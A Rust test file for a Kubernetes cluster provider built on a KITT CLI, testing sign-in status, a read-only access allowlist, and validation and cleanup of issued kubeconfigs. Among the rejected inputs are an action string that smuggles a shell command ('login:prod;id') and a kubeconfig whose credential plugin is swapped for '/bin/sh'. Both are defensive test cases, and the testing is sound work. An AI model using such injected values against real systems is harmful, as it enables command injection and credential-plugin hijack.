use std::sync::Arc;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::Duration;

use jiff::tz::{Offset, TimeZone};
use kuboid_core::provider::ProviderRegistry;
use tempfile::TempDir;

use super::*;
use crate::cli::testing::{ATLAS, FakeRunner, Reply, exit, ok, subcommand_of};
use crate::cli::{CommandSpec, Identity};
use crate::fixtures::{add_cluster, agent_kubeconfig, agent_kubeconfig_yaml, flat_registry, kitt_home};

const SIGNED_IN_PROD: &str = r#"{"identities":[{"environment":"platdev","authenticated":false},{"environment":"staging","authenticated":false},{"environment":"prod","authenticated":true,"expiresAt":"2026-12-15T07:58:56Z"}]}"#;
const SIGNED_OUT: &str = r#"{"identities":[{"environment":"platdev","authenticated":false},{"environment":"staging","authenticated":false},{"environment":"prod","authenticated":false}]}"#;
const CLEANED: &str = r#"{"action":"clean","kubeconfigs":["removed"],"skipped":[]}"#;

/// A provider wired to a fixture KITT home, a temp "agent root" and a scripted runner.
struct Harness {
    provider: KittProvider,
    runner: Arc<FakeRunner>,
    home: TempDir,
    agent_root: TempDir,
}

impl Harness {
    fn new(respond: impl Fn(&CommandSpec, usize) -> Reply + Send + Sync + 'static) -> Self {
        Self::with_policy(AccessPolicy::default(), respond)
    }

    fn with_policy(
        policy: AccessPolicy,
        respond: impl Fn(&CommandSpec, usize) -> Reply + Send + Sync + 'static,
    ) -> Self {
        let (home, agent_root) = (kitt_home(), tempfile::tempdir().expect("temp dir"));
        let runner = FakeRunner::new(respond);
        let provider = KittProvider::new(Handle::current())
            .with_runner(runner.clone())
            .with_atlas(Some(PathBuf::from(ATLAS)))
            .with_home(home.path())
            .with_policy(policy)
            .with_agent_roots(vec![agent_root.path().to_owned()])
            .with_clean_retry_delay(Duration::from_millis(20));
        Self { provider, runner, home, agent_root }
    }

    /// Writes an agent kubeconfig for `context` and returns the `get-kubeconfig` JSON naming it.
    fn issue(&self, id: &str, context: &str) -> (PathBuf, String) {
        let path = agent_kubeconfig(self.agent_root.path(), id, context, "default");
        (path.clone(), issued_json(&path, context))
    }

    async fn entry(&self, uid: &str) -> ClusterEntry {
        let entries = self.provider.list().await.expect("list");
        entries.into_iter().find(|entry| &*entry.id == uid).expect("fixture cluster")
    }

    async fn connect(&self, uid: &str, choices: &[(&str, &str)]) -> Result<Connection, ProviderError> {
        let request =
            ConnectRequest { choices: choices.iter().map(|(key, value)| ((*key).into(), (*value).into())).collect() };
        self.provider.connect(&self.entry(uid).await, &request).await
    }
}

/// `get-kubeconfig` output for a kubeconfig whose context is `<name>.<level>`.
fn issued_json(path: &Path, context: &str) -> String {
    let (name, level) = context.rsplit_once('.').expect("context is <name>.<level>");
    let uid = name.rsplit('-').next().expect("uid");
    format!(
        r#"{{"kubeconfig":"{}","cluster":"{name}","clusterUID":"{uid}","environment":"dev","accessLevel":"{level}","namespace":"default"}}"#,
        path.display()
    )
}

/// Answers `get-kubeconfig` with `issued` and `clean-kubeconfigs` with success.
fn issuing(issued: String) -> impl Fn(&CommandSpec, usize) -> Reply + Send + Sync + 'static {
    move |spec, _| match subcommand_of(spec) {
        "get-kubeconfig" => ok(issued.clone()),
        "clean-kubeconfigs" => ok(CLEANED),
        other => panic!("unexpected command {other}"),
    }
}

fn action_ids(status: &ProviderStatus) -> Vec<&str> {
    status.actions.iter().map(|action| &*action.id).collect()
}

fn agent_error(code: &str, message: &str) -> String {
    format!(r#"{{"code":"{code}","message":"{message}","nextAction":"stop"}}"#)
}

// ---- status / list / actions ------------------------------------------------------------

#[tokio::test]
async fn status_is_unavailable_without_the_cli() {
    let harness = Harness::new(|_, _| panic!("nothing may run"));
    let provider = harness.provider.with_atlas(None);
    let status = provider.status().await;
    let ProviderState::Unavailable { reason } = &status.state else { panic!("expected Unavailable, got {status:?}") };
    assert!(reason.contains("Install it from go/kitt-cli"), "{reason}");
    assert!(status.actions.is_empty());
    assert!(matches!(provider.run_action("login:prod").await, Err(ProviderError::Unavailable(_))));
    assert!(harness.runner.calls().is_empty());
}

#[tokio::test]
async fn status_is_ready_when_signed_in_and_offers_the_remaining_sign_ins() {
    let harness = Harness::new(|_, _| ok(SIGNED_IN_PROD));
    let status = harness.provider.status().await;
    let ProviderState::Ready { detail } = &status.state else { panic!("expected Ready, got {status:?}") };
    assert!(detail.starts_with("Signed in to prod until "), "{detail}");
    assert_eq!(action_ids(&status), ["login:staging", "login:platdev", "refresh"]);
    assert_eq!(&*status.actions[0].label, "Sign in (staging)");
    assert_eq!(status.actions.iter().map(|action| action.interactive).collect::<Vec<_>>(), [true, true, false]);

    // Cached briefly: a second status does not fork the CLI again, and nothing but
    // get-auth-status was ever run.
    harness.provider.status().await;
    assert_eq!(harness.runner.calls().len(), 1);
    assert_eq!(harness.runner.calls_to("get-auth-status").len(), 1);
}

#[tokio::test]
async fn status_asks_for_sign_in_when_no_identity_is_cached() {
    let harness = Harness::new(|_, _| ok(SIGNED_OUT));
    let status = harness.provider.status().await;
    let ProviderState::ActionRequired { message } = &status.state else {
        panic!("expected ActionRequired, got {status:?}")
    };
    assert!(message.starts_with("Not signed in to KITT."), "{message}");
    assert_eq!(action_ids(&status), ["login:prod", "login:staging", "login:platdev", "refresh"]);
}

#[tokio::test]
async fn status_survives_a_broken_cli() {
    let harness = Harness::new(|_, _| exit(1, "", "open /Users/x/.cache/atlassian/atlas/log: operation not permitted"));
    let status = harness.provider.status().await;
    let ProviderState::ActionRequired { message } = &status.state else {
        panic!("expected ActionRequired, got {status:?}")
    };
    assert!(
        message.starts_with("Could not check the KITT sign-in status:") && message.contains("operation not permitted"),
        "{message}"
    );
    assert_eq!(action_ids(&status), ["login:prod", "login:staging", "login:platdev", "refresh"]);
    // Failures are not cached.
    harness.provider.status().await;
    assert_eq!(harness.runner.calls().len(), 2);
}

#[tokio::test]
async fn an_empty_cache_lists_nothing_and_says_how_to_populate_it() {
    let harness = Harness::new(|_, _| ok(SIGNED_IN_PROD));
    let empty = tempfile::tempdir().expect("temp dir");
    let provider = harness.provider.with_home(empty.path());
    assert!(provider.list().await.expect("list").is_empty());
    let status = provider.status().await;
    let ProviderState::ActionRequired { message } = &status.state else {
        panic!("expected ActionRequired, got {status:?}")
    };
    assert!(message.contains("`atlas kitt context`"), "{message}");
    assert!(provider.run_action("refresh").await.expect("refresh").contains("`atlas kitt context`"));
}

#[tokio::test]
async fn list_is_sorted_and_refresh_only_rereads_the_directory() {
    let harness = Harness::new(|_, _| panic!("listing and refreshing must not run the CLI"));
    let titles: Vec<String> =
        harness.provider.list().await.expect("list").iter().map(|entry| entry.title.to_string()).collect();
    assert_eq!(
        titles,
        [
            "apollo-dev-apse2-2jzg",
            "apollo-dev-usc1-pd03",
            "apollo-stg-use1-788h",
            "apollo-prod-usw2-bhdw",
            "search-dev-apse2-pzm7"
        ]
    );

    let name = "apollo-dev-usw2-mpzw";
    add_cluster(harness.home.path(), name, &flat_registry(name, "aws", "us-west-2", ""), &[("read", "default")]);
    std::fs::create_dir_all(harness.home.path().join("cache/clusters/apollo/dev/usw2/bad dir")).expect("mkdir");
    assert_eq!(harness.provider.list().await.expect("list").len(), 5);
    assert_eq!(
        harness.provider.run_action("refresh").await.expect("refresh"),
        "Found 6 clusters (skipped 1 unreadable)"
    );
    assert_eq!(harness.provider.list().await.expect("list").len(), 6);
    assert!(harness.runner.calls().is_empty());
}

#[tokio::test]
async fn login_runs_start_authentication_for_exactly_the_named_environment() {
    let harness = Harness::new(|spec, _| match subcommand_of(spec) {
        "start-authentication" => {
            ok(r#"{"ok":true,"environment":"staging","source":"browser","expiresAt":"2026-12-15T07:58:56Z"}"#)
        }
        _ => ok(SIGNED_OUT),
    });
    harness.provider.status().await;
    let message = harness.provider.run_action("login:staging").await.expect("signed in");
    assert!(message.starts_with("Signed in to staging until "), "{message}");
    let logins = harness.runner.calls_to("start-authentication");
    assert_eq!(logins, [["kitt", "agent", "start-authentication", "--environment", "staging"]]);
    // The cached sign-in status was invalidated.
    harness.provider.status().await;
    assert_eq!(harness.runner.calls_to("get-auth-status").len(), 2);
}

#[tokio::test]
async fn unknown_or_decorated_actions_run_nothing() {
    let harness = Harness::new(|_, _| panic!("nothing may run"));
    for action in [
        "",
        "login",
        "login:",
        "login:production",
        "login:prod --force",
        "login:prod;id",
        "LOGIN:prod",
        "clean",
        "refresh ",
    ] {
        let error = harness.provider.run_action(action).await.expect_err("unknown action");
        assert!(
            matches!(&error, ProviderError::Other(message) if message.starts_with("unknown action")),
            "{action:?}: {error}"
        );
    }
    assert!(harness.runner.calls().is_empty());
}

#[tokio::test]
async fn an_abandoned_sign_in_times_out() {
    let harness = Harness::new(|_, _| Reply::Hang);
    let fast = Timeouts { interactive: Duration::from_millis(30), ..Timeouts::default() };
    let provider = harness.provider.with_timeouts(fast);
    assert!(matches!(provider.run_action("login:prod").await, Err(ProviderError::Timeout(_))));
}

#[test]
fn expiry_is_shown_in_local_time_with_the_date_when_not_today() {
    let tz = TimeZone::fixed(Offset::constant(11));
    let now: Timestamp = "2026-12-15T01:00:00Z".parse().expect("timestamp");
    assert_eq!(until(Some("2026-12-15T07:58:56Z"), now, &tz), " until 18:58");
    assert_eq!(until(Some("2026-12-16T22:05:00Z"), now, &tz), " until 17 Dec 09:05");
    assert_eq!(until(Some("soon"), now, &tz), "");
    assert_eq!(until(None, now, &tz), "");

    let identity = |environment: &str, authenticated, expires_at: Option<&str>| Identity {
        environment: environment.into(),
        authenticated,
        expires_at: expires_at.map(str::to_owned),
    };
    let status = AuthStatus {
        identities: vec![
            identity("platdev", false, None),
            identity("staging", true, None),
            identity("prod", true, Some("2026-12-15T07:58:56Z")),
        ],
    };
    assert_eq!(signed_in_detail(&status, now, &tz), "Signed in to staging, prod until 18:58");
}

// ---- options / policy -------------------------------------------------------------------

fn option_values(option: &ConnectOption) -> Vec<(&str, &str)> {
    option.values.iter().map(|value| (&*value.value, &*value.warning)).collect()
}

#[tokio::test]
async fn only_read_is_offered_by_default() {
    let harness = Harness::new(|_, _| panic!("options must not run the CLI"));
    // 2jzg is cached with read, admin and local; bhdw with read and devro.
    for uid in ["2jzg", "bhdw", "788h"] {
        let options = harness.provider.options(&harness.entry(uid).await).await.expect("options");
        assert_eq!(options.len(), 1, "{uid}");
        assert_eq!(&*options[0].key, "access-level");
        assert_eq!(&*options[0].default, "read");
        assert_eq!(option_values(&options[0]), [("read", "")], "{uid}");
    }
}

#[tokio::test]
async fn nothing_can_opt_in_to_another_level() {
    // What a user might have put in KUBOID_KITT_ALLOW_LEVELS: none of it has any effect.
    let policy = AccessPolicy::parse(Some("devro, admin,local,ADMIN, Local ,argo,write,istio-admin"));
    assert_eq!(policy, AccessPolicy::default());
    let harness = Harness::with_policy(policy, |_, _| panic!("options must not run the CLI"));

    // bhdw is cached with read and devro, 2jzg with read, admin and local.
    for uid in ["bhdw", "2jzg", "788h", "pzm7"] {
        let options = harness.provider.options(&harness.entry(uid).await).await.expect("options");
        assert_eq!(option_values(&options[0]), [("read", "")], "{uid}");
        assert_eq!(&*options[0].default, "read");
    }
}

#[test]
fn the_policy_is_a_closed_allowlist_of_read() {
    for allow in [
        None,
        Some(""),
        Some("admin"),
        Some("admin,local"),
        Some(" ADMIN , Local "),
        Some("devro,admin"),
        Some("write"),
        Some("istio-admin,sysadmin,developer,argo,devro"),
    ] {
        let policy = AccessPolicy::parse(allow);
        for level in ["admin", "local", "Admin", "LOCAL", " admin ", "istio-admin", "sysadmin", "Local-Dev"] {
            assert!(AccessPolicy::is_denied(level), "{level:?} is not denied");
            assert!(!policy.allows(level), "{allow:?} allowed {level:?}");
            assert!(policy.check(level).expect_err("denied").contains("never"), "{allow:?} / {level:?}");
        }
        // Not on the denylist, and still not usable: the allowlist is what decides.
        for level in ["devro", "write", "developer", "argo", "READ", "read ", ""] {
            assert!(!policy.allows(level), "{allow:?} allowed {level:?}");
            let refusal = policy.check(level).expect_err("not allowed");
            assert!(refusal.contains("only connects with the \"read\""), "{refusal}");
            assert!(!refusal.contains("KUBOID_KITT_ALLOW_LEVELS"), "no opt-in may be suggested: {refusal}");
        }
        assert!(policy.allows("read") && policy.check("read").is_ok());
        assert_eq!(policy.warning("read"), "");
        assert_eq!(policy.filter(["read", "admin", "local", "devro", "istio-admin"]), ["read"]);
    }
}

#[tokio::test]
async fn a_cluster_without_an_allowed_level_is_access_denied() {
    let harness = Harness::new(|_, _| panic!("nothing may run"));
    let name = "apollo-dev-apse2-kn9k";
    add_cluster(
        harness.home.path(),
        name,
        &flat_registry(name, "aws", "ap-southeast-2", ""),
        &[("admin", "default"), ("local", "default")],
    );
    harness.provider.run_action("refresh").await.expect("refresh");
    let entry = harness.entry("kn9k").await;

    let error = harness.provider.options(&entry).await.expect_err("denied");
    let ProviderError::AccessDenied(message) = &error else { panic!("expected AccessDenied, got {error:?}") };
    assert!(message.contains("apollo-dev-apse2-kn9k") && message.contains("no cached read access"), "{message}");
    // Neither the entry nor the refusal says which levels the cluster *is* cached with.
    assert!(!message.contains("admin") && !message.contains("local"), "{message}");
    assert_eq!(&*entry.subtitle, "aws · ap-southeast-2 · no read access");
    assert!(!entry.search_text.contains("admin") && !entry.search_text.contains("local"), "{}", entry.search_text);
    assert!(matches!(
        harness.provider.connect(&entry, &ConnectRequest::default()).await,
        Err(ProviderError::AccessDenied(_))
    ));
    assert!(harness.runner.calls().is_empty());
}

#[tokio::test]
async fn namespaces_are_offered_when_there_is_a_choice() {
    let harness = Harness::new(|_, _| panic!("options must not run the CLI"));
    let options = harness.provider.options(&harness.entry("pd03").await).await.expect("options");
    assert_eq!(options.len(), 2);
    assert_eq!(&*options[1].key, "namespace");
    assert_eq!(option_values(&options[1]), [("default", ""), ("kube-system", "")]);
    assert_eq!(&*options[1].default, "default");

    // Without `default`, the first granted namespace is preselected.
    let name = "apollo-dev-apse2-tkq2";
    add_cluster(
        harness.home.path(),
        name,
        &flat_registry(name, "aws", "ap-southeast-2", ""),
        &[("read", "team-b"), ("read", "team-a")],
    );
    harness.provider.run_action("refresh").await.expect("refresh");
    let options = harness.provider.options(&harness.entry("tkq2").await).await.expect("options");
    assert_eq!(&*options[1].default, "team-a");
}

// ---- connect ----------------------------------------------------------------------------

#[tokio::test]
async fn connect_issues_validates_and_hardens_a_read_kubeconfig() {
    let agent_root = tempfile::tempdir().expect("temp dir");
    let path = agent_kubeconfig(agent_root.path(), "0a1b", "apollo-dev-apse2-2jzg.read", "default");
    let harness = Harness::new(issuing(issued_json(&path, "apollo-dev-apse2-2jzg.read")));
    let provider = harness.provider.with_agent_roots(vec![agent_root.path().to_owned()]);
    let entry = provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "2jzg").expect("entry");

    let connection = provider.connect(&entry, &ConnectRequest::default()).await.expect("connected");
    assert_eq!(&*connection.display_name, "apollo-dev-apse2-2jzg");
    assert_eq!(&*connection.detail, "read · default");
    assert_eq!(connection.default_namespace.as_deref(), Some("default"));

    // Exactly one CLI call so far, by UID, with read spelled out.
    let calls = harness.runner.calls();
    assert_eq!(calls.len(), 1);
    assert_eq!(
        calls[0].args,
        ["kitt", "agent", "get-kubeconfig", "2jzg", "--access-level", "read", "--namespace", "default"]
    );

    let config = &connection.config;
    assert_eq!(config.cluster_url.to_string(), "https://127.0.0.1:6443/");
    assert_eq!(config.tls_server_name.as_deref(), Some("example.invalid"));
    assert_eq!(config.default_namespace, "default");
    assert_eq!(config.connect_timeout, Some(Duration::from_secs(10)));
    assert_eq!(config.read_timeout, None);

    // The exec plugin is pinned to the resolved atlas, cannot prompt, and keeps its KUBECONFIG.
    let exec = config.auth_info.exec.as_ref().expect("exec plugin");
    assert_eq!(exec.command.as_deref(), Some(ATLAS));
    assert_eq!(
        exec.args.as_deref(),
        Some(["kitt".to_owned(), "agent".to_owned(), "provide-credential".to_owned()].as_slice())
    );
    assert_eq!(exec.interactive_mode, Some(ExecInteractiveMode::Never));
    let env = exec.env.as_ref().expect("exec env");
    let var = |name: &str| {
        env.iter().find(|entry| entry.get("name").is_some_and(|n| n == name))?.get("value").map(String::as_str)
    };
    assert_eq!(env.len(), 2);
    assert_eq!(var("KUBECONFIG"), path.to_str());
    // `harden_exec` gives the plugin a PATH that includes its own directory (atlas forks `kitt`).
    let atlas_dir = Path::new(ATLAS).parent().and_then(Path::to_str).expect("atlas dir");
    assert!(var("PATH").is_some_and(|value| value.split(':').any(|dir| dir == atlas_dir)));
    assert!(config.auth_info.token.is_none());

    // Cleanup names the exact path and runs once, however often it is requested.
    assert_eq!(provider.live_kubeconfigs(), std::slice::from_ref(&path));
    let cleanup = connection.cleanup.clone().expect("cleanup");
    cleanup.cleanup().await;
    cleanup.cleanup().await;
    provider.cleanup_all().await;
    drop(connection);
    drop(cleanup);
    tokio::time::sleep(Duration::from_millis(50)).await;
    assert_eq!(
        harness.runner.calls_to("clean-kubeconfigs"),
        [["kitt", "agent", "clean-kubeconfigs", "--kubeconfig", path.to_str().expect("utf-8 path")]]
    );
    assert!(provider.live_kubeconfigs().is_empty());
}

#[tokio::test]
async fn connect_passes_the_chosen_namespace_and_rejects_ungranted_ones() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let (path, issued) = harness.issue("0c", "apollo-dev-usc1-pd03.read");
    std::fs::write(&path, agent_kubeconfig_yaml(&path, "apollo-dev-usc1-pd03.read", "kube-system")).expect("rewrite");
    let harness = Harness { runner: FakeRunner::new(issuing(issued)), ..harness };
    let provider = harness.provider.with_runner(harness.runner.clone());
    let entry = provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "pd03").expect("entry");

    let request = |namespace: &str| ConnectRequest { choices: vec![("namespace".into(), namespace.into())] };
    let error = provider.connect(&entry, &request("kube-public")).await.expect_err("not granted");
    assert!(
        matches!(&error, ProviderError::AccessDenied(message) if message.contains("default, kube-system")),
        "{error}"
    );
    assert!(harness.runner.calls().is_empty());

    let connection = provider.connect(&entry, &request("kube-system")).await.expect("connected");
    assert_eq!(&*connection.detail, "read · kube-system");
    assert_eq!(connection.default_namespace.as_deref(), Some("kube-system"));
    assert_eq!(harness.runner.calls()[0].args[3..], ["pd03", "--access-level", "read", "--namespace", "kube-system"]);
}

#[tokio::test]
async fn admin_and_local_are_refused_before_the_cli_is_called() {
    // Even when the environment variable names them and the cluster really grants them.
    let policy = AccessPolicy::parse(Some("admin,local,devro"));
    let harness = Harness::with_policy(policy, |_, _| panic!("nothing may run"));
    for (uid, level) in [("2jzg", "admin"), ("2jzg", "local"), ("2jzg", "ADMIN"), ("pzm7", "local"), ("788h", "admin")]
    {
        let error = harness.connect(uid, &[("access-level", level)]).await.expect_err("refused");
        assert!(
            matches!(&error, ProviderError::AccessDenied(message) if message.contains("never")),
            "{level}: {error}"
        );
    }
    assert!(harness.runner.calls().is_empty());
}

#[tokio::test]
async fn every_level_but_read_is_refused_before_the_cli_is_called() {
    // Whatever the (ignored) opt-in says, and although bhdw really is cached with devro.
    for allow in [None, Some("devro"), Some("devro,write,argo")] {
        let harness = Harness::with_policy(AccessPolicy::parse(allow), |_, _| panic!("nothing may run"));
        for (uid, level) in [("bhdw", "devro"), ("2jzg", "devro"), ("2jzg", "write"), ("2jzg", "READ"), ("2jzg", "")] {
            let error = harness.connect(uid, &[("access-level", level)]).await.expect_err("refused");
            assert!(
                matches!(&error, ProviderError::AccessDenied(message)
                    if message.contains("only connects with the \"read\"") && !message.contains("KUBOID_KITT_ALLOW_LEVELS")),
                "{allow:?} / {level:?}: {error}"
            );
        }
        assert!(harness.runner.calls().is_empty());
    }
}

#[tokio::test]
async fn refusals_do_not_list_the_levels_a_cluster_is_cached_with() {
    let harness = Harness::new(|_, _| panic!("nothing may run"));
    let name = "apollo-dev-apse2-kn9k";
    add_cluster(
        harness.home.path(),
        name,
        &flat_registry(name, "aws", "ap-southeast-2", ""),
        &[("admin", "default"), ("local", "default"), ("devro", "default")],
    );
    harness.provider.run_action("refresh").await.expect("refresh");
    // Explicitly asking for read on a cluster that has everything but read.
    let error = harness.connect("kn9k", &[("access-level", "read")]).await.expect_err("no read grant");
    let ProviderError::AccessDenied(message) = &error else { panic!("expected AccessDenied, got {error:?}") };
    assert!(message.contains("no cached \"read\" access"), "{message}");
    for level in ["admin", "local", "devro"] {
        assert!(!message.contains(level), "{level} in {message}");
    }
    assert!(harness.runner.calls().is_empty());
}

/// The second line of defence: whatever was asked for, a kubeconfig that turns out to carry
/// another (or a denied) access level is discarded and cleaned up.
#[tokio::test]
async fn a_kubeconfig_with_the_wrong_level_is_refused_and_cleaned() {
    for (context, claims_read) in [
        ("apollo-dev-apse2-2jzg.admin", false),
        // The JSON says read, the file says admin: the file is what would be used.
        ("apollo-dev-apse2-2jzg.admin", true),
        ("apollo-dev-apse2-2jzg.local", true),
        ("apollo-dev-apse2-2jzg.devro", true),
    ] {
        let agent_root = tempfile::tempdir().expect("temp dir");
        let path = agent_kubeconfig(agent_root.path(), "0e", context, "default");
        let issued = issued_json(&path, if claims_read { "apollo-dev-apse2-2jzg.read" } else { context });
        // Opting in must not help either.
        let harness = Harness::with_policy(AccessPolicy::parse(Some("admin,local,devro")), issuing(issued));
        let provider = harness.provider.with_agent_roots(vec![agent_root.path().to_owned()]);
        let entry = provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "2jzg").expect("entry");

        let error = provider.connect(&entry, &ConnectRequest::default()).await.expect_err("refused");
        assert!(
            matches!(&error, ProviderError::AccessDenied(message) if message.contains("discarded")),
            "{context}: {error}"
        );
        assert_eq!(
            harness.runner.calls_to("clean-kubeconfigs"),
            [["kitt", "agent", "clean-kubeconfigs", "--kubeconfig", path.to_str().expect("utf-8 path")]],
            "{context}"
        );
        assert!(provider.live_kubeconfigs().is_empty());
    }
}

#[tokio::test]
async fn kubeconfigs_of_the_wrong_shape_are_refused_and_cleaned() {
    let good_context = "apollo-dev-apse2-2jzg.read";
    type Mutate = fn(&Path, &Path) -> PathBuf;
    let cases: [(&str, Mutate); 6] = [
        ("two contexts", |path, _| {
            let yaml = agent_kubeconfig_yaml(path, "apollo-dev-apse2-2jzg.read", "default").replace(
                "current-context:",
                "- name: apollo-dev-apse2-2jzg.admin\n  context:\n    cluster: 2jzg\n    user: 2jzg\ncurrent-context:",
            );
            std::fs::write(path, yaml).expect("write");
            path.to_owned()
        }),
        ("no contexts", |path, _| {
            std::fs::write(path, "apiVersion: v1\nkind: Config\nclusters: []\ncontexts: []\nusers: []\n")
                .expect("write");
            path.to_owned()
        }),
        ("static token instead of an exec plugin", |path, _| {
            let yaml = agent_kubeconfig_yaml(path, "apollo-dev-apse2-2jzg.read", "default");
            let yaml =
                format!("{}    token: not-a-real-token\n", &yaml[..yaml.find("    exec:").expect("exec stanza")]);
            std::fs::write(path, yaml).expect("write");
            path.to_owned()
        }),
        ("another credential plugin", |path, _| {
            let yaml = agent_kubeconfig_yaml(path, "apollo-dev-apse2-2jzg.read", "default")
                .replace("command: atlas", "command: /bin/sh");
            std::fs::write(path, yaml).expect("write");
            path.to_owned()
        }),
        ("another cluster", |path, _| {
            std::fs::write(path, agent_kubeconfig_yaml(path, "apollo-prod-usw2-bhdw.read", "default")).expect("write");
            path.to_owned()
        }),
        ("not yaml", |path, _| {
            std::fs::write(path, "{{{{ nope").expect("write");
            path.to_owned()
        }),
    ];
    for (case, mutate) in cases {
        let agent_root = tempfile::tempdir().expect("temp dir");
        let path = agent_kubeconfig(agent_root.path(), "0f", good_context, "default");
        let path = mutate(&path, agent_root.path());
        let harness = Harness::new(issuing(issued_json(&path, good_context)));
        let provider = harness.provider.with_agent_roots(vec![agent_root.path().to_owned()]);
        let entry = provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "2jzg").expect("entry");

        let error = provider.connect(&entry, &ConnectRequest::default()).await.expect_err(case);
        assert!(matches!(error, ProviderError::Other(_) | ProviderError::AccessDenied(_)), "{case}: {error}");
        assert!(!error.to_string().contains("not-a-real-token"), "{case}: {error}");
        assert_eq!(harness.runner.calls_to("clean-kubeconfigs").len(), 1, "{case}");
        assert_eq!(harness.runner.calls_to("clean-kubeconfigs")[0][4], path.to_str().expect("utf-8 path"), "{case}");
        assert!(provider.live_kubeconfigs().is_empty(), "{case}");
    }
}

/// A path the CLI returned is process output. If it is not a file inside KITT's agent
/// directory it is not known to be Kuboid's, so it must not be loaded, tracked **or cleaned**.
#[tokio::test]
async fn a_path_outside_the_agent_directory_is_refused_and_never_cleaned() {
    let good_context = "apollo-dev-apse2-2jzg.read";
    type Relocate = fn(&Path, &Path) -> PathBuf;
    let cases: [(&str, Relocate); 5] = [
        ("outside the agent directory", |path, root| {
            let elsewhere = root.join("elsewhere");
            std::fs::create_dir_all(&elsewhere).expect("mkdir");
            let moved = elsewhere.join(".agent-0f");
            std::fs::rename(path, &moved).expect("move");
            moved
        }),
        ("a KITT cache kubeconfig", |path, root| {
            let cache = root.join(".kube").join("kitt").join("cache").join("2jzg");
            std::fs::create_dir_all(&cache).expect("mkdir");
            let moved = cache.join("config-cmVhZCxkZWZhdWx0");
            std::fs::rename(path, &moved).expect("move");
            moved
        }),
        ("a symlink", |path, root| {
            let link = root.join("kitt-agent-501").join(".agent-link");
            std::os::unix::fs::symlink(path, &link).expect("symlink");
            link
        }),
        ("a directory", |path, _| path.parent().expect("agent dir").to_owned()),
        ("a missing file", |path, _| path.with_file_name(".agent-missing")),
    ];
    for (case, relocate) in cases {
        for claimed_context in [good_context, "apollo-dev-apse2-2jzg.admin", "apollo-prod-usw2-bhdw.read"] {
            let agent_root = tempfile::tempdir().expect("temp dir");
            let path = agent_kubeconfig(agent_root.path(), "0f", good_context, "default");
            let path = relocate(&path, agent_root.path());
            // The level and cluster mismatches reported in the JSON must not reach a clean either.
            let harness = Harness::new(issuing(issued_json(&path, claimed_context)));
            let provider = harness.provider.with_agent_roots(vec![agent_root.path().to_owned()]);
            let entry =
                provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "2jzg").expect("entry");

            let error = provider.connect(&entry, &ConnectRequest::default()).await.expect_err(case);
            assert!(
                matches!(&error, ProviderError::Other(message) if message.contains("unusable kubeconfig")),
                "{case}: {error}"
            );
            assert_eq!(harness.runner.calls_to("get-kubeconfig").len(), 1, "{case}");
            assert!(harness.runner.calls_to("clean-kubeconfigs").is_empty(), "{case}: cleaned an unverified path");
            assert!(provider.live_kubeconfigs().is_empty(), "{case}");
        }
    }
}

#[tokio::test]
async fn a_missing_kubeconfig_env_entry_is_added_and_a_present_one_is_kept() {
    let agent_root = tempfile::tempdir().expect("temp dir");
    let path = agent_kubeconfig(agent_root.path(), "10", "apollo-dev-apse2-2jzg.read", "default");
    let expected = Expected {
        uid: "2jzg".into(),
        level: "read".into(),
        atlas: PathBuf::from(ATLAS),
        roots: vec![agent_root.path().to_owned()],
    };
    let kubeconfig_env = |loaded: &Loaded| {
        let exec = loaded.kubeconfig.auth_infos[0]
            .auth_info
            .as_ref()
            .and_then(|user| user.exec.as_ref())
            .expect("exec")
            .clone();
        let env = exec.env.unwrap_or_default();
        env.iter()
            .filter(|entry| entry.get("name").is_some_and(|name| name == "KUBECONFIG"))
            .map(|entry| entry["value"].clone())
            .collect::<Vec<_>>()
    };

    // KITT's own entry is kept verbatim, even when it spells the path differently.
    let yaml = agent_kubeconfig_yaml(
        Path::new("/private/tmp/kitt-agent-501/.agent-10"),
        "apollo-dev-apse2-2jzg.read",
        "default",
    );
    std::fs::write(&path, yaml).expect("write");
    let loaded = load_agent_kubeconfig(&path, &expected).expect("loaded");
    assert_eq!(kubeconfig_env(&loaded), ["/private/tmp/kitt-agent-501/.agent-10"]);

    // Without one, the plugin could not find its state (and would inherit the ambient value).
    let yaml = agent_kubeconfig_yaml(&path, "apollo-dev-apse2-2jzg.read", "default");
    let start = yaml.find("      env:").expect("env");
    let end = yaml.find("      installHint").expect("installHint");
    std::fs::write(
        &path,
        format!(
            "{}      interactiveMode: Always\n{}",
            &yaml[..start],
            yaml[end..].replace("      interactiveMode: Never\n", "")
        ),
    )
    .expect("write");
    let loaded = load_agent_kubeconfig(&path, &expected).expect("loaded");
    assert_eq!(kubeconfig_env(&loaded), [path.to_str().expect("utf-8 path")]);
    let exec = loaded.kubeconfig.auth_infos[0].auth_info.as_ref().and_then(|user| user.exec.as_ref()).expect("exec");
    assert_eq!(exec.interactive_mode, Some(ExecInteractiveMode::Never));
    assert_eq!(exec.command.as_deref(), Some(ATLAS));
}

#[tokio::test]
async fn cluster_not_cached_is_retried_once_with_refresh_cache() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let (path, issued) = harness.issue("11", "apollo-dev-apse2-2jzg.read");
    let runner = FakeRunner::new(move |spec, index| match (subcommand_of(spec), index) {
        ("get-kubeconfig", 0) => exit(1, &agent_error("CLUSTER_NOT_CACHED", "cluster 2jzg is not cached"), ""),
        ("get-kubeconfig", _) => ok(issued.clone()),
        _ => ok(CLEANED),
    });
    let provider = harness.provider.with_runner(runner.clone());
    let entry = provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "2jzg").expect("entry");
    provider.connect(&entry, &ConnectRequest::default()).await.expect("connected on retry");

    let calls = runner.calls_to("get-kubeconfig");
    assert_eq!(calls.len(), 2);
    assert!(!calls[0].contains(&"--refresh-cache".to_owned()));
    assert_eq!(calls[1][3..], ["2jzg", "--access-level", "read", "--namespace", "default", "--refresh-cache"]);
    assert_eq!(provider.live_kubeconfigs(), [path]);
}

#[tokio::test]
async fn a_repeated_cluster_not_cached_is_reported_after_exactly_two_attempts() {
    let harness = Harness::new(|_, _| exit(1, &agent_error("CLUSTER_NOT_CACHED", "cluster 2jzg is not cached"), ""));
    let error = harness.connect("2jzg", &[]).await.expect_err("still not cached");
    assert!(matches!(&error, ProviderError::Other(message) if message.contains("CLUSTER_NOT_CACHED")), "{error}");
